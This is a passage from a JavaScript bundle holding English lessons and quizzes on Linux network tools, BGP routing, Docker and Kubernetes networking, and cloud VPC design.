<h2 id="toolbox">The rest of the toolbox</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Command</th><th>Answers the question</th></tr>
<tr><td><code>ping -c 3 host</code></td><td>Is it reachable, and how long is the round trip?</td></tr>
<tr><td><code>traceroute host</code> / <code>mtr host</code></td><td>Which routers are on the way, and where does it get slow?</td></tr>
<tr><td><code>dig +short example.com A</code></td><td>What does DNS say? (<code>@1.1.1.1</code> asks a specific server)</td></tr>
<tr><td><code>curl -v https://host</code></td><td>Does the web server answer? Shows TLS and HTTP headers.</td></tr>
<tr><td><code>nc -zv host 443</code></td><td>Is this TCP port open?</td></tr>
<tr><td><code>sudo tcpdump -ni eth0 port 53</code></td><td>What packets are actually on the wire?</td></tr>
</table></div>

${e("Changing things (and making it stick)",`
<p><code>ip</code> can change the network too, but only until the next reboot:</p>
<pre class="code"><span class="k">$</span> sudo ip addr add 10.0.0.5/24 dev eth1
<span class="k">$</span> sudo ip link set eth1 up
<span class="k">$</span> sudo ip route add 10.20.0.0/16 via 10.0.0.1</pre>
<p>Permanent settings live in the distribution’s network manager: <strong>netplan</strong> YAML on Ubuntu, <strong>NetworkManager</strong> (<code>nmcli</code>) on desktops, or <code>systemd-networkd</code> files. Firewall rules are handled by <strong>nftables</strong> (<code>nft list ruleset</code>), the successor of iptables.</p>`)}
${e("Network namespaces: how containers get their own network",`
<p>A <strong>network namespace</strong> is a separate copy of the whole network stack: its own interfaces, routes and firewall. Docker and Kubernetes use them so each container sees only its own <code>eth0</code>.</p>
<pre class="code"><span class="k">$</span> sudo ip netns add lab
<span class="k">$</span> sudo ip link add veth0 type veth peer name veth1   <span class="c"># a virtual cable</span>
<span class="k">$</span> sudo ip link set veth1 netns lab                  <span class="c"># plug one end into the namespace</span>
<span class="k">$</span> sudo ip netns exec lab ip addr                     <span class="c"># run a command inside it</span></pre>`)}
`,checks:[{after:"ip",q:"Which command answers “which way would a packet to 1.1.1.1 go?”",a:["ip route get 1.1.1.1","ip neigh","ip -br addr"],c:0,why:"It looks up the route the kernel would actually use, including gateway and source address."},{after:"ss",q:"A service listens on 0.0.0.0:22. Who can reach it?",a:["Anyone who can reach this machine over the network","Only the machine itself","Nobody"],c:0,why:"0.0.0.0 means every interface; 127.0.0.1 would mean only local programs."},{after:"toolbox",q:"Which tool checks whether one TCP port is open?",a:["dig","ping","nc -zv host 443"],c:2,why:"netcat tries a TCP connection; ping has no ports at all."}],quiz:[{q:"Which command shows the Linux routing table?",a:["ip addr","ip route","ss -t","dig"],c:1,why:"`ip route` lists the routes, including the default gateway."},{q:"`ss -tulpn` shows a service on 127.0.0.1:5432. Who can connect to it?",a:["Anyone on the Internet","Only programs on the same machine","Only the local subnet","Nobody, it is closed"],c:1,why:"127.0.0.1 is the loopback address: only local processes can reach it."},{q:"Which tool shows the actual packets on an interface?",a:["tcpdump","ip neigh","curl","ping"],c:0,why:"tcpdump captures and prints packets; Wireshark is its graphical cousin."},{q:"What replaced ifconfig and netstat on modern Linux?",a:["ipconfig and nslookup","ip and ss","nmap and mtr","route and arp"],c:1,why:"iproute2 brought `ip` (addresses, links, routes) and `ss` (sockets)."}]},{id:"bgp",level:"pro",icon:"🌐",color:"#4cc9ff",minutes:13,title:"BGP: how the Internet is glued together",summary:"Autonomous systems, peering and transit, path selection, and what happens when routes are hijacked.",body:`
<h2 id="as">A network of networks</h2>
<p>The Internet has no centre. It is about 75 000 independent networks called <strong>autonomous systems</strong> (AS), each run by one organisation and identified by an <strong>AS number</strong>: Deutsche Telekom is AS3320, Cloudflare AS13335, Google AS15169. Inside its AS an operator routes however it likes (OSPF, IS‑IS). <em>Between</em> ASes there is exactly one protocol: <strong>BGP</strong>, the Border Gateway Protocol.</p>
${t("Each AS is a country with its own road system. BGP is the set of border agreements: which neighbour will carry traffic to which destinations, and on what terms.")}

<h2 id="announce">Announcing prefixes</h2>
<p>Every AS <strong>announces</strong> the IP prefixes it owns to its neighbours, for example AS13335 says “I have 104.16.0.0/13”. Neighbours pass the announcement on, each adding its own AS number to the <strong>AS path</strong>. A router far away might learn:</p>
<pre class="code">104.16.0.0/13  via AS3320 AS1299 AS13335
104.16.0.0/13  via AS6939 AS13335         <span class="c"># shorter AS path</span></pre>
<p>The AS path is also how BGP avoids loops: a router rejects any route whose path already contains its own AS number.</p>

<h2 id="choose">Choosing a path</h2>
<p>BGP is a <strong>path-vector</strong> protocol, and it chooses by <em>policy</em> first, not speed. Simplified order of the decision:</p>
<ol>
<li>Highest <strong>local preference</strong>: the operator’s own business choice (“prefer the customer link, it pays us”).</li>
<li>Shortest <strong>AS path</strong>.</li>
<li>Lowest <strong>MED</strong>: a hint from the neighbour about which of its entry points to use.</li>
<li>Then tie-breakers such as eBGP over iBGP, nearest exit, lowest router ID.</li>
</ol>
${s("BGP sessions run over <strong>TCP port 179</strong> between two configured neighbours. Nothing is discovered automatically; every peering is set up by hand.")}

<h2 id="money">Transit, peering and customers</h2>
<ul>
<li><strong>Transit</strong>: you pay a bigger network to carry your traffic to the entire Internet.</li>
<li><strong>Peering</strong>: two networks exchange traffic for each other’s customers for free, often at an <strong>Internet Exchange Point</strong> (IXP) such as DE‑CIX in Frankfurt.</li>
<li>Rule of thumb: announce your customers’ routes to everyone, but peers’ and providers’ routes only to your customers. Breaking this rule creates a <strong>route leak</strong>.</li>
</ul>

<h2 id="hijack">When BGP goes wrong</h2>
<p>BGP trusts what neighbours say. If an AS announces someone else’s prefix, or a <em>more specific</em> one (a /24 inside their /22 wins, because routers prefer the longest match), traffic flows to the wrong place. This is a <strong>BGP hijack</strong>. Famous cases: Pakistan Telecom accidentally took YouTube offline worldwide in 2008, and in 2021 Facebook withdrew its own routes and vanished from the Internet for six hours.</p>
${o("The defence is <strong>RPKI</strong>: owners sign which AS may announce their prefixes (a ROA), and routers drop announcements that fail validation. Adoption is growing but not universal.")}

${e("iBGP, route reflectors and anycast",`
<p><strong>eBGP</strong> runs between ASes; <strong>iBGP</strong> carries the learned routes to all border routers inside one AS. Because iBGP doesn’t pass routes on between internal peers, large networks use <strong>route reflectors</strong> instead of a full mesh.</p>
<p><strong>Anycast</strong> uses BGP on purpose: many data centres announce the same prefix (for example 1.1.1.1), and every user is routed to the nearest one. DNS root servers and CDNs work this way.</p>`)}
`,checks:[{after:"as",q:"What is an autonomous system?",a:["A self-driving router","One network run by one organisation, with its own AS number","A type of IP address"],c:1,why:"The Internet is about 75 000 of them, linked by BGP."},{after:"announce",q:"How does the AS path prevent loops?",a:["A router rejects routes that already contain its own AS number","Routes expire after 10 seconds","Only one AS may announce"],c:0,why:"If it sees itself in the path, the route has already gone round in a circle."},{after:"choose",q:"What does BGP look at first when choosing a path?",a:["The fastest link","The shortest AS path","Local preference, the operator’s business choice"],c:2,why:"BGP decides by policy first; the AS path length only comes second."},{after:"money",q:"Two networks exchange their customers’ traffic for free. What is that called?",a:["Peering","Transit","A route leak"],c:0,why:"Transit is paid access to the whole Internet; peering is a free swap, often at an IXP."}],quiz:[{q:"What does BGP connect?",a:["Hosts within a LAN","Autonomous systems","Switch ports","DNS servers to resolvers"],c:1,why:"BGP is the routing protocol between autonomous systems, i.e. between independent networks."},{q:"An attacker announces 203.0.113.0/24, the victim announces 203.0.113.0/22. Where does traffic to 203.0.113.10 go?",a:["To the victim, it was first","To the attacker: the more specific prefix wins","It is split evenly","Nowhere, the routes cancel out"],c:1,why:"Routers use longest-prefix match, so the /24 beats the /22. That is why hijacks with more specific prefixes work."},{q:"Which port and transport does a BGP session use?",a:["UDP 179","TCP 179","TCP 443","UDP 520"],c:1,why:"BGP neighbours talk over a TCP connection on port 179."},{q:"What protects against announcements of prefixes you don’t own?",a:["TLS","RPKI route origin validation","NAT","DNSSEC"],c:1,why:"RPKI lets owners sign which AS may originate a prefix; routers reject invalid announcements."}]},{id:"containers",level:"pro",icon:"🐳",color:"#4cc9ff",minutes:14,title:"Docker & Kubernetes networking",summary:"Bridge networks, published ports, pods, services and ingress: how containers find each other.",body:`
<h2 id="docker">Every container gets its own network</h2>
<p>Each Docker container runs in its own <strong>network namespace</strong>: it has its own <code>eth0</code>, its own IP and its own <code>localhost</code>. By default Docker plugs it into the <strong>bridge</strong> network <code>docker0</code>, a virtual switch on the host, typically using 172.17.0.0/16. The host NATs that private range to the outside, just like a home router.</p>
<pre class="code"><span class="k">$</span> docker run -d --name web -p 8080:80 nginx
<span class="k">$</span> docker inspect -f '{{.NetworkSettings.IPAddress}}' web
<span class="c">172.17.0.2</span></pre>
${t("The host is an apartment building with one street address. <code>-p 8080:80</code> is the doorbell sign that says “ring 8080 to reach the flat whose door is 80”.")}

<h2 id="ports">Publishing ports</h2>
<p>From outside, nothing can reach 172.17.0.2. <code>-p 8080:80</code> tells Docker to forward the host’s port 8080 to port 80 inside the container (port forwarding, DNAT). Format: <code>host:container</code>.</p>
${o("<code>-p 5432:5432</code> publishes on <em>all</em> host interfaces, and Docker’s rules can bypass a host firewall like ufw. For something only the host should reach, write <code>-p 127.0.0.1:5432:5432</code>.")}

<h2 id="dns">Containers talking to each other</h2>
<p>On a <strong>user-defined network</strong> (<code>docker network create app</code>, or every Docker Compose project) Docker runs a small DNS server: containers reach each other <strong>by name</strong>. The <code>web</code> container connects to <code>db:5432</code>, and no ports need to be published for that.</p>
<pre class="code"><span class="c"># compose.yaml</span>
services:
  web: { image: myapp, ports: [<span class="s">"8080:80"</span>] }   <span class="c"># reachable from outside</span>
  db:  { image: postgres }                    <span class="c"># only reachable as db:5432 inside</span></pre>

<h2 id="k8s">Kubernetes: pods and services</h2>
<p>Kubernetes groups containers into <strong>pods</strong>. Every pod gets its own IP, and every pod can reach every other pod without NAT, across all nodes. A <strong>CNI plugin</strong> (Calico, Cilium, Flannel …) builds that flat network.</p>
<p>Pods come and go and change IPs, so you never address them directly. A <strong>Service</strong> gives a stable virtual IP and DNS name (<code>db.shop.svc.cluster.local</code>) and load-balances to the pods whose labels match.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Service type</th><th>Reachable from</th></tr>
<tr><td><code>ClusterIP</code> (default)</td><td>only inside the cluster</td></tr>
<tr><td><code>NodePort</code></td><td>a port (30000–32767) on every node</td></tr>
<tr><td><code>LoadBalancer</code></td><td>an external load balancer from the cloud provider</td></tr>
</table></div>

<h2 id="ingress">Ingress: one entrance for HTTP</h2>
<p>Instead of one load balancer per service, an <strong>Ingress</strong> (or the newer Gateway API) is an L7 router: <code>shop.example/</code> goes to the <code>web</code> service, <code>shop.example/api</code> to <code>api</code>, with TLS terminated in one place. <strong>NetworkPolicies</strong> are the firewall: “only pods labelled <code>app=web</code> may talk to <code>db</code> on 5432”.</p>

${e("How a Service really works: kube-proxy",`
<p>A ClusterIP exists on no interface. <strong>kube-proxy</strong> (or eBPF in Cilium) writes NAT rules on every node: a packet to 10.96.12.7:5432 is rewritten to one of the real pod IPs, chosen at random. The Service IP is a promise kept by firewall rules.</p>`)}
`,checks:[{after:"docker",q:"What is localhost inside a Docker container?",a:["The host machine","The container itself","The Docker Hub"],c:1,why:"Each container has its own network namespace, so localhost is just the container."},{after:"ports",q:"How do you publish a database port so only the host itself can reach it?",a:["-p 5432:5432","-p 127.0.0.1:5432:5432","-p 0.0.0.0:5432"],c:1,why:"Binding to 127.0.0.1 keeps it off the network; plain -p publishes on all interfaces."},{after:"dns",q:"Do containers on the same Compose network need published ports to talk to each other?",a:["No, they reach each other by name directly","Yes, always","Only for databases"],c:0,why:"Publishing is only for traffic from outside the host."},{after:"k8s",q:"Why don’t you address Kubernetes pods by their IP?",a:["Pods have no IP","It is forbidden","Pods come and go and change their IP"],c:2,why:"That is why a Service puts a stable IP and name in front of them."},{after:"ingress",q:"What acts as the firewall between pods?",a:["Ingress","NetworkPolicy","ClusterIP"],c:1,why:"A NetworkPolicy says which pods may talk to which, on which ports."}],quiz:[{q:"What does `docker run -p 8080:80 nginx` do?",a:["Container port 8080 to host port 80","Host port 8080 forwards to container port 80","Opens both ports on the Internet router","Limits nginx to 80 connections"],c:1,why:"The format is host:container, so the host’s 8080 forwards to port 80 inside."},{q:"In Docker Compose, how does the web container reach the database service `db`?",a:["Only through a published port on the host","By the name db on the shared network","Through 127.0.0.1","It cannot without Kubernetes"],c:1,why:"User-defined networks have built-in DNS, so service names resolve to container IPs."},{q:"Which Kubernetes object gives a stable IP and name in front of changing pods?",a:["Deployment","Service","ConfigMap","Namespace"],c:1,why:"A Service keeps a fixed virtual IP and DNS name and load-balances to matching pods."},{q:"Which Service type is only reachable inside the cluster?",a:["LoadBalancer","NodePort","ClusterIP","Ingress"],c:2,why:"ClusterIP, the default, is an internal virtual IP."}]},{id:"cloud-vpc",level:"pro",icon:"☁️",color:"#8b7bff",minutes:13,title:"Cloud networking: VPCs",summary:"Your own private network in the cloud: subnets, route tables, internet and NAT gateways, security groups.",body:`
<h2 id="vpc">A data centre made of software</h2>
<p>In AWS, Azure (“VNet”) or Google Cloud you don’t plug in cables. You create a <strong>VPC</strong> (Virtual Private Cloud): an isolated private network with an address range you choose, for example <code>10.0.0.0/16</code>. Everything you build lives inside it, and nobody else’s traffic can see it.</p>
${t("A VPC is a fenced plot of land. Subnets are the buildings on it, route tables are the signposts, and gateways are the gates in the fence.")}

<h2 id="subnets">Public and private subnets</h2>
<p>You carve the VPC into <strong>subnets</strong>, each in one <strong>availability zone</strong> (a separate data centre). Whether a subnet is “public” depends only on its route table:</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Subnet</th><th>Route table</th><th>Typical content</th></tr>
<tr><td>public 10.0.1.0/24</td><td><code>0.0.0.0/0 → internet gateway</code></td><td>load balancers, bastion host</td></tr>
<tr><td>private 10.0.2.0/24</td><td><code>0.0.0.0/0 → NAT gateway</code></td><td>app servers</td></tr>
<tr><td>isolated 10.0.3.0/24</td><td>only the local VPC route</td><td>databases</td></tr>
</table></div>

<h2 id="gateways">Gateways</h2>
<ul>
<li><strong>Internet gateway</strong> (IGW): two-way access to the Internet for instances with a public IP.</li>
<li><strong>NAT gateway</strong>: lets private instances reach out (updates, APIs) while nothing from outside can start a connection in. It’s the home-router NAT, as a service.</li>
<li><strong>Peering, Transit Gateway, VPN</strong>: connect VPCs to each other or to your office.</li>
</ul>

<h2 id="sg">Security groups and network ACLs</h2>
<p>A <strong>security group</strong> is a stateful firewall attached to each instance: you only list what’s <em>allowed in</em> (for example TCP 443 from anywhere, TCP 5432 only from the app servers’ security group), and replies are allowed automatically. <strong>Network ACLs</strong> sit on the subnet, are stateless, and have numbered allow and deny rules.</p>
${o("The classic cloud breach is not clever hacking: it’s a security group allowing <code>0.0.0.0/0</code> on SSH or a database port. Reference other security groups instead of wide IP ranges.")}

${e("Planning address ranges",`
<p>Pick VPC ranges that don’t overlap with your office or with other VPCs you might ever connect: overlapping ranges can’t be routed to each other. Leave room: a /16 per VPC split into /20 or /24 subnets is common. The cloud reserves a few addresses in every subnet (AWS: the first four and the last).</p>`)}
`,checks:[{after:"vpc",q:"What is a VPC?",a:["Your own isolated private network in the cloud","A virtual server","A cloud firewall rule"],c:0,why:"You pick its address range and build everything inside it."},{after:"subnets",q:"Where do databases typically go?",a:["Public subnet","Private subnet with NAT","Isolated subnet with only the local route"],c:2,why:"Databases need no Internet at all; only the app servers talk to them."},{after:"gateways",q:"Which gateway gives two-way Internet access to instances with a public IP?",a:["NAT gateway","Internet gateway","Transit gateway"],c:1,why:"The NAT gateway only allows outbound; the internet gateway works both ways."},{after:"sg",q:"What is the classic cloud security mistake?",a:["A security group open to 0.0.0.0/0 on SSH or a database port","Too many subnets","Using a NAT gateway"],c:0,why:"Allow only what’s needed, ideally by referencing other security groups."}],quiz:[{q:"What makes a subnet “public” in a VPC?",a:["Its name","A route 0.0.0.0/0 to an internet gateway","A /24 prefix","Running a web server"],c:1,why:"Public means the subnet’s route table sends Internet traffic to the internet gateway."},{q:"App servers in a private subnet need to download updates, but must not be reachable from the Internet. What do they need?",a:["An internet gateway route","A NAT gateway route","A public IP each","A bigger subnet"],c:1,why:"A NAT gateway allows outbound connections while blocking unsolicited inbound ones."},{q:"How do security groups handle reply traffic?",a:["You must allow replies explicitly","They are stateful: replies are allowed automatically","Replies always go through NAT","They block all replies"],c:1,why:"Security groups track connections, so return traffic of an allowed connection is permitted."},{q:"Why should two VPCs you want to connect not both use 10.0.0.0/16?",a:["It costs more","Overlapping ranges can’t be routed between them","AWS forbids it","DNS breaks"],c:1,why:"A router can’t tell which side 10.0.1.5 is on if both networks use the same range."}]},...n,...i,...d];export{l as MODULES_EN};
